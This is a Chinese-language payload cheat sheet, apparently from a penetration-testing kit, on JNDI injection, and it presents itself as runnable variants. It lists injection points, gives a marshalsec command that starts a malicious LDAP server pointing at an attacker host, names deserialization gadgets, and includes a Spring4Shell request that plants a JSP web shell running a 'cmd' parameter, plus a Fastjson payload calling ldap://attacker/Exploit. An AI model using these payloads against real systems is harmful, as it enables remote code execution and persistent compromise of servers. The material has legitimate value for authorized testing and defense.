# payload 原文 · jndi-injection

> 来源：DJ 原包 jndi-injection.md，代码块原样搬入（5 块 / 19 行）。
> 用法：`payload形态库.md` 讲形态分类；本文件给**可直接跑的具体变体**。不要通读，按需 grep。


## 2.1 探测点矩阵（每个都试）

```text
Header: User-Agent / Referer / X-Forwarded-For / X-Api-Version / X-Client-Name / Authorization
Query:  ?version= / ?debug= / ?msg= / ?user= / ?path=
Body:   JSON 任意字段 / form 任意字段 / XML 任意字段
Login:  username / password / captcha 字段
```


## 2.3 LDAP 恶意服务器搭建

```bash
# 用 marshalsec 起恶意 LDAP
java -cp marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.jndi.LDAPRefServer "http://attacker:8080/#Exploit"
# Exploit.class 编译含 static { Runtime.exec("ping xxx.dnslog.cn"); }
```


## 三、JDK 版本路由（关键）

```text
LDAP 返回 javaSerializedObject → 后端反序列化 → 触发本地 gadget
常见 gadget：
- org.apache.naming.factory.BeanFactory (Tomcat 自带，最常用)
- com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl
- javax.el.ELProcessor.eval() (Tomcat EL)
```


## 四、Spring param-expression（CVE-2022-22965）

```text
POST / HTTP/1.1
class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di%20if(%22j%22.equals(request.getParameter(%22p%22)))%7B%20java.io.InputStream%20in%20%3D%20%25%7Bc1%7Di.getRuntime().exec(request.getParameter(%22cmd%22)).getInputStream()%3B%20...
class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp
class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT/
class.module.classLoader.resources.context.parent.pipeline.first.prefix=shell
class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat=
```


## 五、Fastjson JNDI（参考 deserialization.md）

```json
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker/Exploit","autoCommit":true}
```
